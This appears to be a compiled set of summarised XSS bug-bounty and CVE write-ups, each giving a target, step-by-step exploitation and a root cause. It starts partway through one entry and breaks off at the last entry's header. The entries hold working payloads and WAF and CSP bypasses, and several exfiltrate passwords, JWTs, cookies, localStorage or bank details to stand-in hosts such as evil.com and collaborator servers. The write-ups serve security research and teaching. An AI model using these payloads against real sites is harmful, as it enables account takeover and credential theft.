**Severity/Bounty:** Not stated

1. Map the app: collect subdomains and endpoints, then grep the collected URLs for keywords (`admin`, `panel`, `dev`, `internal`).
2. `/admin/login` exists. Default credentials and SQLi payloads fail - don't stop there.
3. Fuzz for hidden parameters on the login page with Arjun: `arjun -u https://redacted.redacted.com/admin/login`. It reports an undocumented parameter, `perspective`.
4. Confirm reflection: `?perspective=asdf1234` appears in the page source inside an attribute.
5. Break out of the attribute with a double quote and inject a handler: `?perspective=asdf"onload%3d"alert('xss')"asdf`.
6. The handler fires on the unauthenticated login page - report the reflected XSS with the parameter-discovery step (the login page itself is a valid, pre-auth target).
Root cause: The login page reflects an undocumented query parameter into an HTML attribute without encoding, so an event handler executes pre-authentication.

> Source: https://sl4x0.medium.com/how-i-found-xss-on-admin-page-without-login-fe165a5f89c2

---

## Four reflected XSS on a VDP found with ParamSpider, kxss and gau, one WAF bypass

**Target:** Vulnerability disclosure program (redacted) - login pages

**Severity/Bounty:** Not stated (4 reports, Bugcrowd)

1. Collect parameters at scale: `python3 paramspider -d example.com -o parameters.txt`.
2. Filter for unfiltered reflection: `cat parameters.txt | kxss` - a hit shows the exact characters that survive (`\" ' < > $ | ( ) ` : ; { }`).
3. Two endpoints showed the same parameter name, `goto`, on `www.example.com/login.jsp?goto=` and `cloud.example.com/login.html?goto=`.
4. Inject the breakout payload: `\"><img src=x onerror=\"alert('POC')\">` - both fired.
5. Pivot on the parameter name: `site:example.com inurl:\"?goto=\"` via Google dorks for more hosts, then `gau example.com | grep \"?goto=\"` for archived URLs.
6. Visit each candidate and inject; the third XSS needed a WAF-specific bypass (case/encoding variations on the same payload).
7. Report each host separately - the same parameter name usually recurs across an organisation's apps.
Root cause: Login redirect parameters are reflected into HTML without encoding, and the same parameter name is reused across sibling applications, so one reflection pattern yields several XSS instances.

> Source: https://medium.com/@DrakenKun/how-i-was-able-to-find-4-cross-site-scripting-xss-on-vulnerability-disclosure-program-e2f39199ae16

---

## XSS inside a hidden input: attribute escape plus a Firefox accesskey/onclick trick

**Target:** Private HackerOne program - search/filter form

**Severity/Bounty:** Not stated

1. A parameter is reflected inside a hidden input: `<input type=\"hidden\" name=\"SourceName\" id=\"SourceName\" value=\"hey\">`.
2. Escape the value attribute with a double quote. The app returns 500 on `<` and `>`, so you cannot close the tag and open a new one.
3. Stay inside the tag and add a handler: `\" onfocus=\"alert(1)\" autofocus=\"` - injected, but it never fires, because a `type=hidden` input can never receive focus.
4. Find a handler that does not need focus. PortSwigger's XSS cheat sheet documents that `accesskey` + `onclick` works on hidden inputs - in Firefox only.
5. Final payload: `\" accesskey=\"X\" onclick=\"alert(1)\"` - the victim presses ALT+SHIFT+X and the handler fires.
6. Report with the interaction caveat; the lesson is that the injection context (inside a hidden input, no `<>` allowed) dictates the payload set, so read the cheat sheet per context instead of trying generic payloads.
Root cause: The parameter is reflected unescaped inside a hidden input's value attribute, and since tags are filtered the payload must stay in-attribute - where only Firefox's accesskey/onclick combination can trigger execution.

> Source: https://infosecwriteups.com/dont-give-up-on-xss-fun-firefox-xss-3fce0ee297a

---

## Four companies, four bugs: HTML injection with Referer leak (Google), IDOR + parameter pollution (Twitter), recon-only (Apple), WAF-bypass XSS (Dell)

**Target:** Google, Twitter, Apple, Dell (public programs)

**Severity/Bounty:** Not stated

1. Google: `POST /v1/project/contact` with `{\"name\":\"<h1>ATTACK@aaa.com</h1>\"}` - the HTML renders in the admin ticket view. Escalate with `<pre><img src=\"//<collaborator>\"></pre>`: the admin's browser fetches it and the Referer carries the internal project/user id.
2. Twitter: team invites produce `POST /v1/team/delete` with `{\"key\":\"<32 hex>\"}`. Change the key and the response flips from 403 to 204 - delete any member of any team. The key is a user id visible in the profile URL (`/user/<key>/`), so enumerate it.
3. Twitter (continued): the share-profile endpoint takes `?url=<profile-url>` and appends `&u=https://evil.com` - the redirect goes to `https://evil.com/user/<key>/`, leaking the key and giving an open redirect.
4. Apple: gobuster/assetfinder for subdomains, find a default 404 host, then opendoor for directories; 403 directories are enumerated with `ffuf -w raft-large-files.txt`; pull JS from the discovered files and mine it with linkfinder, then screenshot everything.
5. Dell: `search.html?t=<keyword>,<payload>` reflects your input, but `\" onclick=alert(1)` is blocked. Map the WAF transformations by sending characters and watching the echo: space is allowed, `\"\"` becomes `\"`, `((` becomes `(`. Final payload `\"\"'onclick=\"\"confirm((1))\"\"` executes.
6. Report each per program - and note the WAF-bypass method: discover the sanitiser's character map before crafting the payload.
Root cause: Each target trusts one input it should not: unencoded HTML in a contact form (with Referer leak), a user-id key used as the only authorization for team deletion, and a WAF that normalises characters into a working handler.

> Source: https://medium.com/@rezaduty/play-with-google-twitter-apple-dell-a90777faa779

---

## WAF bypassed by fuzzing the PortSwigger XSS cheat sheet: only onpointerrawupdate survived

**Target:** Redacted bug bounty target - `?charset=` parameter

**Severity/Bounty:** Not stated

1. The `charset` parameter (`?charset=%C3%A9a`) is reflected into the page, but the WAF blocks every standard payload.
2. Do not guess: use the PortSwigger XSS cheat sheet as a fuzz list. First fuzz *tags* - send `?charset=<TAG>` for every tag in the cheat sheet (Burp Intruder) and note which tags are not blocked.
3. Then fuzz *events* the same way (`<xss onEVENT=...>`) and note which event handlers pass the filter.
4. Combine an allowed tag with an allowed event - the cheat sheet page for that combination shows the working browser-specific form.
5. On this target the only surviving combination was `"><xss onpointerrawupdate=console.log('XSS')>Click_Here_Click_Here...` and it only executes in Chrome.
6. Verify in a real browser: moving the cursor over the element fires the handler repeatedly (pointerrawupdate is high-frequency), proving execution.
7. Report with the WAF-bypass method documented - the client-side sanitiser/WAF signature set is the root problem, not one payload.
Root cause: The WAF/sanitiser blocklist misses less-common tag/event combinations, so an unusual event handler (`onpointerrawupdate`) passes the filter and executes.

> Source: https://jowin922.medium.com/reflected-xss-on-target-with-tough-waf-waf-bypass-3b7efd1ef2bc

---

## Reflected XSS on a bug bounty target escalated to credential theft to justify the $2,000

**Target:** Redacted bug bounty target (PlayStation-account themed page)

**Severity/Bounty:** USD 2000

1. Find the reflection: a search/redirect parameter reflects unencoded input into the page body.
2. Confirm execution with a minimal payload, then work out how the parameter is used (here it ends up inside a `javascript:`-capable context, so `javascript:` payloads execute).
3. Do not stop at `alert(1)`: the report value is in the impact. Case 1 - defacement: `javascript:document.getElementsByTagName('body')[0].innerHTML='<h1>hacked</h1>'`.
4. Case 2 - credential phishing in place: replace the body with a fake "Link PlayStation Network Account - Verify Your Password" form and exfiltrate the typed value: `javascript:document.getElementsByTagName('body')[0].innerHTML='<b>Link PlayStation Network Account</b><input type="password" id="pwd"><input type="submit" value="Link Account" onclick=window.location.href="//evil.com?pwd="+document.getElementById("pwd").value>'`.
5. Host the exfiltration endpoint and confirm the password arrives when the form is submitted.
6. Report the reflected XSS with the phishing PoC - same-origin credential capture is what lifts a reflected XSS out of the low-severity bucket.
Root cause: The parameter is reflected into a JavaScript-capable context without encoding, so a `javascript:` URI executes and lets the attacker replace the page with a same-origin credential phishing form.

> Source: https://p4n7h3rx.medium.com/how-i-got-a-2000-bounty-with-rxss-e6f45f987793

---

## XSS through the payment gateway callback: strException in a hidden input, Cloudflare bypassed with a decimal entity

**Target:** Popular Indian movie-ticketing site (redacted) - donation flow

**Severity/Bounty:** Not stated (rewarded with credit points)

1. The site pays researchers in credit points, so pick a low-traffic feature: a DONATION campaign. Donate a token amount and watch the whole flow in Burp.
2. Two directions exist: requests from the site to Paytm, and the *callback* from Paytm back to the site. Test the callback - it is the one developers forget.
3. In the callback request one parameter, `strException`, is reflected into a hidden input: `<input type="hidden" name="strException" value="...">` and `">` survives unencoded.
4. Injecting the full payload gets a Cloudflare block. Do not brute-force it: encode the payload's characters as HTML decimal entities, e.g. `<svg onload=alert&#0000000040"1")>`.
5. Injecting that inside the value attribute does not execute yet - you are inside an attribute, so balance the quotes: `<svg onload=alert&#0000000040"1")><"">`.
6. That breaks out of the hidden input and executes on the callback page.
7. Report the reflection plus the WAF-bypass encoding - the callback endpoint is the interesting surface, and the entity encoding defeats the signature match.
Root cause: The payment-gateway callback reflects the strException parameter into a hidden input value without encoding, and the WAF signature is defeated by HTML decimal entities, allowing script execution on the site's origin.

> Source: https://medium.com/@tarang.parmar/xss-on-most-popular-entertaining-website-2fbf5a88df0f

---

## XSS on Bing that only fired for work/school (Microsoft 365) accounts

**Target:** Bing.com (Microsoft) - search results page

**Severity/Bounty:** Hall of Fame (MSRC), Top Researchers Q2 2022

1. Test the search box on Bing with a harmless payload and note the reflection context in the results page.
2. The pop-up fired on the first attempt - but verify before reporting: open an incognito window and repeat.
3. The payload does not fire in incognito. Check which account is signed in: the original browser was signed into a *work/school* (Azure AD) account.
4. Repeat with a personal Microsoft account: no execution. So the vulnerable render path exists only for organisational accounts (different results template).
5. Reproduce cleanly: sign in with a work/school account, search the payload, then click the search bar again - the second interaction triggers the execution.
6. Report to MSRC with the account-type distinction spelled out (that detail is what makes the report reproducible) and the exact interaction sequence.
7. Lesson for triage: a payload that works only in one account context is still valid - always test the same input across account types, tenants and signed-out state.
Root cause: Bing renders search input unencoded in the organisational (work/school) account result template, a code path not exercised by personal accounts, so the XSS only fires for Azure AD signed-in users.

> Source: https://medium.com/@niraj1mahajan/hacking-the-search-bar-the-story-of-discovering-and-reporting-an-xss-vulnerability-on-bing-com-cac2f241835

---

## Blind XSS in a post title and body fired on admin.redacted.com ($2,000)

**Target:** Bugcrowd private program (redacted) - blog/post feature

**Severity/Bounty:** USD 2000

1. Create a normal account and open the "create post" page - title and body are the inputs that will be rendered somewhere else (admin dashboard / report view).
2. Fire a blind XSS payload in both fields. The payload that worked wraps the base64 loader in an image/video onerror so it survives HTML sanitisers: `"><img src=x id=<base64> onerror=eval(atob(this.id))><video><source onerror=eval(atob(this.id)) id=<base64>>` where the base64 decodes to `var a=document.createElement("script");a.src="https://y1.xss.ht";document.body.appendChild(a);`.
3. Publish the post, then log in with a second account, open the post URL and use the "report content" feature - this is what pushes the content into the admin UI.
4. Wait for the collector (XSSHunter): the hit reports `admin.redacted.com` as the execution origin, i.e. the admin dashboard renders the post fields unencoded.
5. Screenshot the hit (URL, referer, DOM, cookies if exposed) and note which field fired - report both the stored XSS and the admin-panel context.
6. The program paid $2,000 eight days after submission.
7. Root lesson: any user content that staff will review (reports, tickets, moderation queues) is a blind-XSS surface - one payload per distinct surface, and use the report flow to force the render.
Root cause: Post title/body are stored unencoded and rendered in the admin dashboard when staff review reported content, so a stored blind XSS executes in the administrator's session on the admin origin.

> Source: https://medium.com/@feribytex/blind-xss-fired-on-admin-panel-worth-2000-abe2c83279b5

---

## Stored XSS inside a sandboxed 'embed HTML' block: alert() is blocked, but localStorage is not

**Target:** Redacted SaaS (bug bounty) - embed HTML feature

**Severity/Bounty:** Not stated (raised to P2 after the chain)

1. Find a user-content embed feature - here two modes, "Embed URL" and "Embed HTML".
2. Test the URL embed for SSRF first (AWS metadata, localhost); it fails, so switch to the HTML block.
3. Send SVG/XML/JS payloads: only HTML is stored, and it renders in an iframe whose `document.domain` is your own host (ngrok), not the target's.
4. `alert()`, `confirm()`, `prompt()` and `print()` are all blocked by the iframe sandbox, so change the goal from "popup" to "DOM access" - `console.log(document.cookie)` executes and can read the target page.
5. Cookie-only impact is P4 here: the sensitive session value is an HttpOnly JWT.
6. Look for the same token elsewhere - the app also keeps the JWT in `localStorage` under `id_token`.
7. Payload: `document.location="https://attacker-server?victim_jwt_token="+document.localStorage.getItem("id_token")`.
8. Confirm the exfil with Burp Collaborator, then replay the stolen JWT to take over the account; report the stored XSS plus the token-theft chain.
Root cause: The embed-HTML block stores and renders attacker HTML in an iframe sandbox that still permits script execution and same-origin DOM access, and the session JWT is kept in localStorage instead of an HttpOnly cookie, so the sandbox bypass ends in account takeover.

> Source: https://infosecwriteups.com/interesting-stored-xss-in-sandboxed-environment-to-full-account-takeover-32e541062938

---

## Two stored XSS via SVG profile-picture upload

**Target:** Redacted target - profile photo upload on two subdomains

**Severity/Bounty:** Not stated

1. In profile settings, upload JPG/PNG/JPEG normally, then try an SVG - it is accepted.
2. The upload validates neither the extension nor the file content.
3. Craft an SVG that carries script: `<?xml version="1.0" standalone="no"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg"><polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/><script type="text/javascript">alert("XSS")</script></svg>`.
4. Upload it as the avatar and open the stored file directly (open image in a new tab): the script executes on the target origin.
5. Repeat on another subdomain of the same target - the same upload handling is deployed there, so the second instance is a separate finding.
6. Report the missing type/content validation plus the direct-render path (serve user uploads from a separate origin with `Content-Disposition`/CSP).
Root cause: The avatar upload validates neither file type nor SVG content, so an uploaded SVG is stored and served from the application origin where its embedded script executes.

> Source: https://medium.com/@ahmedelbolaqy/how-i-was-able-to-find-2-stored-xss-via-svg-file-upload-273d1609a057

---

## RXSS in an href: javascript:// plus a double-encoded newline bypassed the redirect filter and took over accounts

**Target:** Private program - www.redacted.com / my.redacted.com

**Severity/Bounty:** Not stated

1. Two assets in scope: `www.redacted.com` and `my.redacted.com`. Sign up at www with Burp recording.
2. Many endpoints carry a `redirect` parameter. Open redirect is explicitly in scope but normal payloads fail; `?redirect=https://google.com\@www.redacted.com` works because browsers turn `\` into `/`.
3. In Burp history find an unfamiliar endpoint `/profile/login/form/?redirect=https://redacted.com/` - the value is reflected inside an `href` attribute.
4. Filters block `>`, `<` and `"`. Test the `javascript:` scheme - the word "javascript" is not blocked.
5. Constraints: the value must have `://` right after the scheme, must not contain two consecutive slashes after that, and must contain `www.redacted.com` immediately after `//` or `\@www.redacted.com` at the end.
6. `//` starts a JS comment, so the payload needs a newline. A literal `%0a` is decoded by the server before storage, so double-encode it: `%250a`.
7. Final payload: `javascript://;%250a+alert(document.cookie,'\@www.redacted.com/')` - it executes in the `my.redacted.com` origin.
8. Chain to takeover: the login form lives on the same origin, so the script can read/act on the session and the account is compromised when a victim opens the link.
Root cause: The redirect parameter is written into an href without encoding and the scheme blocklist allows `javascript:`, while the path/URL constraints are satisfied with a semicolon and a double-encoded newline that ends the JS comment.

> Source: https://infosecwriteups.com/rxss-inside-href-attribute-bypassing-lots-of-weird-checks-to-takeover-accounts-b4c8b4e70877

---

## Netflix Smart TV self-XSS turned real: cookie injection turned a device-name payload into session poisoning

**Target:** Netflix (Bugcrowd) - Smart TV sign-in-code flow

**Severity/Bounty:** P3 (Medium)

1. Use the TV flow: the TV shows a sign-in code, the phone browser at `netflix.com/tv8` enters it.
2. The TV's device name is reflected on the phone page - user-controlled input.
3. Rename the TV to an XSS payload, generate a new code and enter it from an unauthenticated browser: the payload renders (self-XSS so far).
4. Turn it into a session-poisoning primitive: the payload is stored server-side against a UUID, and `https://www.netflix.com/?flwssn=<uuid>` sets the `flwssn` cookie to that UUID for anyone who opens the link.
5. When the victim later presses "login", the app reads the cookie and executes the stored payload - no interaction with the payload itself, so it is no longer self-XSS.
6. The window was 10 minutes; refreshing the stored code extends it.
7. Report as P3 self-XSS chained with cookie injection, leading to account takeover under specific circumstances.
Root cause: The TV device name is stored unencoded and later executed on the web origin, and an attacker-controlled query parameter writes the payload's UUID into the victim's cookie, so the stored script runs in the victim's session without self-XSS interaction.

> Source: https://ltsirkov.medium.com/netflix-smart-tv-chaining-self-xss-with-session-poisoning-3eb7c78c7914

---

## Character-limit XSS: splitting one payload across two fields rebuilt an executing img tag and stole localStorage

**Target:** Meeting/presentation web app (redacted)

**Severity/Bounty:** Not stated

1. Map the app: it is used for presentations and meetings, and both the profile First Name and a notification body are rendered in the meeting/admin UI.
2. First Name accepts special characters but only 15 characters; the notification body allows 88 characters, filters `<>` but allows single and double quotes.
3. Test each field alone - neither is exploitable. Then realise the two values are concatenated into the same HTML attribute when rendered.
4. Put the tag opening in First Name: `<img src='` (exactly 15 characters).
5. Start the notification body with `'` to close the src attribute, then add `onerror=alert()`. The browser auto-completes the quotes, so the concatenated markup is a valid `<img src='...' onerror=...>`.
6. `alert()` fires. The body limit (88 chars) rules out `encodeURIComponent()`, so use `btoa()` for exfiltration:
   `' onerror='new Image().src=//127.0.0.1/?s=${btoa(JSON.stringify(localStorage))}'`
7. When a victim inside the meeting loads the notification, the request reaches your server with base64-encoded localStorage. Decode it, import the values with a localStorage manager extension in your own browser, reload - you are logged in as the victim.
8. Report the two-field concatenation as the root cause, not a single-field filter gap.
Root cause: Two independently filtered inputs are concatenated into one HTML attribute at render time, so a partial tag in the 15-char First Name plus an attribute break-out in the 88-char notification body reconstructs an executing img onerror that exfiltrates the victim's localStorage session.

> Source: https://infosecwriteups.com/bypassing-character-limit-xss-using-spanned-payload-7301ffac226e

---

## Blind XSS smuggled in the User-Agent: a backend error log rendered it inside the admin portal

**Target:** Private program - admin portal (redacted)

**Severity/Bounty:** High

1. Map the admin portal; directory brute force and JS review surface parameters but nothing directly exploitable.
2. Notice that illegal characters in parameter values throw a generic error ("check the logs") - the app logs request data.
3. In Burp add a Match and Replace rule: match `User-Agent` and replace it with an XSS Hunter payload (`"><script src=//<your-xsshunter-domain>></script>`), so every proxied request carries it.
4. Browse the application normally; the payload is stored in the backend logs.
5. When an administrator opens the log viewer the payload executes and XSS Hunter emails you the URL, a screenshot and the admin's cookies.
6. Do not escalate with the admin cookies; report the blind XSS in the admin area (rated high, fixed within days).
7. Fix: encode log output and strip or encode control characters before rendering logs.
Root cause: User-Agent values are stored verbatim in backend logs and rendered unencoded in the administrator's log viewer, so a header-borne payload executes inside the admin session.

> Source: https://medium.com/@armandjasharaj/pentest-tales-smuggling-blind-xss-through-an-admin-portals-front-door-935d953e17f5

---

## CVE-2023-1410: stored XSS in Graphite's Function Description tooltip executes in any dashboard that uses the function

**Target:** Graphite-web (CVE-2023-1410)

**Severity/Bounty:** Not stated (CVE)

1. Understand the trust boundary: a Graphite data source can be attached to a dashboard, and every function in the query editor has a Function Description tooltip that is inserted into the DOM without sanitisation.
2. Reproduce locally first: `make devenv sources=graphite`, then open the Graphite container console.
3. Edit `/opt/graphite/webapp/graphite/render/functions.py` and change the `description` of any function (the author used `aggregateSeriesLists`) to `"><img src=x id=<base64-payload> onerror=eval(atob(this.id))>`.
4. Reload Graphite, open a dashboard, add the function to a query and hover the function name - the tooltip renders the description and the payload executes.
5. Real-world impact: because connecting to public data sources is common, an attacker can host a Graphite instance whose function descriptions carry the payload. When a victim uses that source in a query and hovers the function, the payload runs in the victim's dashboard origin - enough to create an admin user or steal the session.
6. Fix: escape function descriptions on render (in the template and in the tooltip component) and treat data-source metadata as untrusted input.
Root cause: Function Description values supplied by the data source are inserted into the dashboard DOM without sanitisation, so stored XSS planted in a shared or public Graphite instance executes in the context of every user who opens a query containing that function.

> Source: https://infosecwriteups.com/cve-2023-1410-stored-xss-in-the-graphite-function-description-tooltip-165bdc32154c

---

## KiwiTCMS CVE-2023-36809: a test-plan name rendered unescaped, with CSP defeated by a same-origin uploaded JS file

**Target:** KiwiTCMS 12.4 (open-source test management)

**Severity/Bounty:** CVE-2023-36809 - stored XSS with CSP bypass

1. Create a parent test plan named `hello` and reference it from a child plan: the child renders a breadcrumb link whose text is the parent's name - inject HTML there and confirm it renders.
2. Basic XSS payloads are filtered or render blank, so read the Django source (v12.4): `tcms/testplans/urls.py` -> `TestPlanGetView` (DetailView) -> template `testplans/get.html` -> `_tree_view_html` in `models.py` builds the link from the raw `TestPlan.name` without `escape`.
3. The payload executes but CSP blocks inline and external scripts.
4. CSP bypass: Test Plans accept file attachments; upload a `.js` file containing the payload and reference it from the injected HTML with `<script src="/uploads/<file>.js">` - same origin, so CSP allows it.
5. Trigger the stored XSS by opening the child plan (or any page rendering the tree) and confirm with `alert(document.domain)`.
6. Report the unescaped model field and the upload-driven CSP bypass; fixed as CVE-2023-36809 (the advisory also covers the unrestricted file upload reported separately).
Root cause: The test-plan tree link was built from the raw name without HTML escaping, and user-uploaded JS files were served from the application origin, giving a same-origin script that bypassed the CSP.

> Source: https://medium.com/@mahshooq/improper-neutralization-of-input-during-web-page-generation-stored-xss-in-kiwitcms-6d798f74d71

---

## A book title carrying a payload fired stored XSS in Google Books' preview viewer (VRP P1 / S1)

**Target:** Google Books (Google VRP)

**Severity/Bounty:** P1 / Severity S1 (awarded by Google VRP)

1. Pick Google Books as the target and think about what a user can publish there: books and their metadata.
2. Type the payload into the search/title field: `"><img src="x" onerror=alert(1337) />`, and publish it as the title of a book - it is accepted and indexed.
3. Open the book's "Preview" view: the title is rendered unescaped and the `onerror` handler executes.
4. Confirm with a harmless `alert(document.domain)`, then check who else renders the title (search results, the author's page, the reader) so the report shows the real exposure.
5. Report to the Google VRP team; it was acknowledged as a "nice catch" with Priority P1 and Severity S1 and was rewarded.
6. Takeaway: any feature that lets a user create a named object that is later rendered in a viewer is an XSS sink - publish the payload as the name and open every view of it.
Root cause: The book title was inserted into the preview/search templates without HTML escaping, so attacker-supplied markup executed for every viewer.

> Source: https://medium.com/@cavdarbashas/how-i-found-an-stored-xss-on-google-books-732d9eb64e36

---

## CVE-2023-39612: a non-admin's own files served as HTML with an attacker token in the query string gave an admin takeover and RCE on FileBrowser

**Target:** FileBrowser < 2.25.0 (self-hosted file manager)

**Severity/Bounty:** CVE-2023-39612 - XSS with CSP bypass leading to admin takeover and RCE

1. Create a non-admin user and upload two files: `xss.htm` containing `<script src="/api/raw/poc/xss.js?auth=<jwt_token of the normal user>">`, and `xss.js` containing `alert(document.cookie)`.
2. FileBrowser serves uploaded files raw at `/api/raw/<path>` and also accepts the JWT as a query parameter (`?auth=`), which is what lets the file be fetched by someone else's token.
3. Build the attack URL: `http://host:port/api/raw/poc/xss.htm?auth=<non-admin jwt>&inline=true`.
4. `inline=true` matters - without it the HTML is served as an attachment and never executes; with it the page is rendered, and because the file belongs to the attacker the admin's own cookie would 404 the request, hence the attacker token in the query string.
5. Get the admin to open the URL (the app has a built-in "share file with user" feature, which is a natural delivery path): the script executes in the admin's session and the admin's token is exfiltrated.
6. With the admin token you have the admin account, and FileBrowser's admin console runs commands - the same path gives RCE on the host.
7. Report with both file names, the raw URL and the `inline=true`/`auth=` mechanics; fixed in 2.25.0.
Root cause: The raw file endpoint served user-uploaded HTML inline and accepted an authentication token as a URL parameter, so an attacker's own file executed in another user's session and bypassed the CSP.

> Source: https://febinj.medium.com/cve-2023-39612-csp-bypasss-xss-to-achieve-admin-account-takeover-remote-command-execution-in-b0488dce64ec

---

## A shared SSO widget loaded CSS and JS from an attacker-supplied `elementsUrl`, which put script on 130+ sites at once

**Target:** Shared identity/SSO component used by many customer sites (bug bounty)

**Severity/Bounty:** P1 (script execution on 130+ customer domains)

1. While crawling with waymore and katana, notice an endpoint with an interesting parameter: `http://target/v2/sso.php?env=<name>&elementsUrl=<url>`.
2. The page imports its CSS and JS from that `elementsUrl` - and the request goes out from the browser (no SSRF), so the base URL is fully attacker-controlled.
3. Host your own `styles.css` and `redacted.config.js` on a server you control; the config file contains `document.title = "..."; alert(document.domain);`.
4. Point the widget at your server: `http://target/v2/sso.php?env=redacted&elementsUrl=https://yourhost/` and the page now executes your script.
5. Scale it: a short loop over the subdomain list (`for i in $(cat subs); do curl $i | grep elementsUrl; done`) found more than ten affected subdomains, and dorking the parameter found over 130 further domains running the same shared service.
6. Report the shared service as the single root cause (it must not accept an arbitrary origin for its assets) and list the affected consumers - the blast radius is the interesting part of this bug.
Root cause: The shared component trusted a client-supplied base URL for its script and stylesheet assets, so one parameter value gave script execution on every site embedding it.

> Source: https://mchklt.medium.com/misconfiguration-leads-to-p1-xss-6c9be7fc4c8f

---

## Blind XSS in the name fields, split across two inputs to beat the 50-character limit, ended in an admin takeover

**Target:** Application (pentest engagement)

**Severity/Bounty:** Critical (admin account takeover)

1. Put a blind XSS payload in the username field at registration: `<svg Only=1 onload="alert(1)">`. It fires in the admin panel - the tester could see it because the engagement included admin-panel access.
2. The cookie-stealing payload does not fit: the name field accepts at most 50 characters, and every short variant (a short webhook URL, a compact payload) still exceeded it.
3. Look at how the admin panel renders the record: the first and last name are concatenated before display. So the payload can be split in half - first name and last name - and the panel glues them back together.
4. Split it exactly at 50 characters per field: `<svg Only=1 onload="window.location='https://<collaborator>?X='+document.cookie` in the first field and the remainder in the second.
5. The admin panel renders the concatenated string, the script executes, and the cookie lands in the collaborator - full admin takeover.
6. Report both the blind XSS and the bypass of the length limit, and note that the fix is output encoding (not input length), with the fields validated separately.
Root cause: The application rendered the first and last name concatenated in the admin panel without escaping, and the 50-character per-field limit could be defeated by splitting one payload across the two fields, giving stored XSS with an admin session takeover.

> Source: https://medium.com/@0x3adly/how-i-bypassed-input-limit-to-get-admin-ato-f2d56f40f505

---

## Reflected XSS bypassing Cloudflare + WAF to exfiltrate /my-account/bank-details

**Target:** private program (example.com)

**Severity/Bounty:** ->

1. Referral feature passes the user's email + referral code in URL parameters; reflection found in the page.
2. ">"><img src=1 onerror=alert()> is blocked by Cloudflare.
3. "<img only src=1 onerror=alert()>" (extra attribute noise to break the WAF signature) executes.
4. document.cookie is useless (HttpOnly); the WAF also blocks eval-based payloads.
5. WAF-safe execution: <svg/ONxss='0'/ONload=location=window[`atob`]`amF2YXNjcmlwdDphbGVydCgxKQ==`; - mixed-case event handlers + base64-decoded javascript: URI.
6. Data exfiltration: javascript:fetch('https://example.com/my-account/bank-details').then(r=>r.text()).then(data=>fetch(`https://collab.example?data=${encodeURIComponent(data)}`));
7. After the victim navigates to the payload URL the payload lands in the Referer header and the WAF starts blocking the fetches; fix by adding {referrerPolicy: 'no-referrer'} to the fetch options - bank details then exfiltrate to the collaborator.

Root cause: Unencoded reflection of referral parameters; WAF signatures defeated by attribute noise, mixed-case handlers and base64-decoded javascript: URIs, and the referrer-based WAF rule defeated with referrerPolicy no-referrer.

> Source: https://medium.com/@mayankchoubey507/exfiltrating-sensitive-information-via-reflected-xss-bypassing-cloudfare-d82d9ccc24d6

---

## CVE-2024-28436 - reflected XSS in D-Link DAP session_login.php reload parameter

**Target:** D-Link DAP-2230/2310/2330/2360/2553/2590/2690/2695/3520/3662

**Severity/Bounty:** CVE-2024-28436

1. Locate internet-exposed devices with the Shodan dork http.html:"/session_login.php".
2. The reload parameter of /session_login.php (the authentication/session page) reflects input without sanitization.
3. Inject arbitrary JavaScript via the reload parameter - it executes in the context of the device's admin session.

Root cause: Unsanitized reflection of the reload parameter in the login page across the D-Link DAP firmware family.

> Source: https://djallalakira.medium.com/cve-2024-28436-cross-site-scripting-vulnerability-in-d-link-dap-products-3596976cc99f

---

## Reflected XSS by breaking out of an inline script's JS string

**Target:** sub.target.com (VDP)

**Severity/Bounty:** valid, later ruled out-of-scope

1. Recon (crtsh.py + subfinder, dedup, httpx) surfaced sub.target.com with statistics, articles and a search.
2. Intercept a stats click in Burp: the request sub.target.com/data?data=123&data2=456&name=... reflects the name parameter in the response.
3. Inspect the reflection: the payload appears in THREE spots, one inside an inline <script> block as var queryString = {"name":"<payload>"}.
4. Break out of the JS string context by closing the script tag first: name=</script><script>alert(1)</script>
5. Final PoC link: sub.target.com/data?data=123&data2=456&name=</script><script>alert(1)</script>

Root cause: Unencoded reflection of the name parameter inside an inline script's string literal allows closing the script context and injecting a new one.

> Source: https://medium.com/@jsamia/how-i-found-my-first-dom-based-xss-a79f342d50d6

---

## Reflected XSS + HTML injection in the DMRC intranet login msg parameter

**Target:** intranet.dmrc.org (Delhi Metro Rail Corporation)

**Severity/Bounty:** -> (fixed after disclosure)

1. Enumerate subdomains and hidden directories with Gobuster and SecLists wordlists.
2. Analyze GET parameters on the discovered intranet pages.
3. The login page https://intranet.dmrc.org/department/login/login.php?msg= reflects the msg parameter without encoding - injected HTML renders and JavaScript executes on the search/login results page.
4. Report via responsible disclosure; DMRC fixed the flaw.

Root cause: The msg GET parameter is reflected into the login page without output encoding or input validation, allowing arbitrary HTML and script injection.

> Source: https://medium.com/@abhishekaswal777/finding-bug-dmrc-reflected-xss-and-html-injection-fe4361a1db60

---

## Stored XSS via SVG upload (onload) escalated to server-side cookie leak and full-page phishing overlay

**Target:** example.com image-resolution site (VDP)

**Severity/Bounty:** ->

1. Find a file-upload feature on an image tool site; test whether SVG uploads are accepted (SVG is XML and can carry script).
2. Upload an SVG with an onload handler: <svg ... onload="alert(document.cookie)"> - opening the hosted file in a new tab executes the script (stored XSS).
3. Escalate impact: use the stored XSS to leak cookies from the server side and to overlay/replace the legitimate page content with an Amazon-style phishing page - demonstrating credential theft against real users of the site.
4. Report through the VDP channel.

Root cause: The upload feature accepts SVG files and serves/host-renders them in a context that executes embedded JavaScript; no sanitization of SVG event handlers.

> Source: https://medium.com/@mdnafeed3/unveiling-a-stored-xss-vulnerability-example-com-under-the-spotlight-37d0895cebca

---

## Reflected XSS by breaking out of a hidden input's value attribute on a job-portal search

**Target:** redacted.com job portal

**Severity/Bounty:** ->

1. Search the job-portal form (GET /job-search?title=...&match=...); inputs strip special characters from the visible fields, but the reflected page re-renders the title inside <input type="text" ... value="PAYLOAD">.
2. Break out of the value attribute: title="><script type="text/javascript">alert()</script> - the quote closes the attribute and the script tag executes.
3. The application also returns verbose CodeIgniter-style database errors (Error Number: 1064 with SQL fragment) on malformed input - secondary information disclosure.

Root cause: The search parameter is reflected into the value attribute of an input tag without HTML-encoding, allowing attribute breakout and script injection; SQL errors are additionally echoed to the client.

> Source: https://interc3pt3r.medium.com/xss-vulnerability-in-a-technical-assessment-application-lessons-learned-and-security-measures-9321ee4c7639

---

## Unicode-encoded payload bypass on a SaaS search parameter - reflected XSS across 50+ Shopify stores

**Target:** third-party SaaS search app used by Shopify stores (50+ brands)

**Severity/Bounty:** -> (responsible disclosure)

